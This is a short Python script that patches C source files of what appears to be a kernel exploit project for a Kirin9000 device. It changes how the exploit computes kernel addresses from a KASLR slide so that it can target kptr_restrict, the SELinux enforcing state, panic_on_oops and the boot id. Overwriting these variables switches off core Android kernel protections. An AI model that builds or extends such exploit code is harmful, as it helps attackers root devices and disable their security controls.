p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()
s = s.replace("""        if (!strcmp(tw, "bootid"))
            target = g_slide + OFF_SYSCTL_BOOTID;
        else if (!strcmp(tw, "panic"))
            target = g_slide + OFF_PANIC_ON_OOPS;      /* also clears +0x1c */
        else if (!strcmp(tw, "kptr"))
            target = g_slide + OFF_KPTR_RESTRICT;
        else if (!strcmp(tw, "enforcing"))
            target = g_slide + OFF_SELINUX_STATE;""",
"""        if (!strcmp(tw, "bootid"))
            target = KERN_TEXT + g_slide + OFF_SYSCTL_BOOTID;
        else if (!strcmp(tw, "panic"))
            target = KERN_TEXT + g_slide + OFF_PANIC_ON_OOPS;  /* +0x1c too */
        else if (!strcmp(tw, "kptr"))
            target = KERN_TEXT + g_slide + OFF_KPTR_RESTRICT;
        else if (!strcmp(tw, "enforcing"))
            target = KERN_TEXT + g_slide + OFF_SELINUX_STATE;""")
open(p, 'w', encoding='utf-8', newline='\n').write(s)

h = r'E:\Kirin9000-43499\work\timer-98260\src\targets.h'
t = open(h, encoding='utf-8').read()
t = t.replace("#define OFF_SYSCTL_BOOTID", "#define KERN_TEXT            0xffffffc010000000ULL  /* link-time _text */\n\n#define OFF_SYSCTL_BOOTID")
open(h, 'w', encoding='utf-8', newline='\n').write(t)
print('patched')
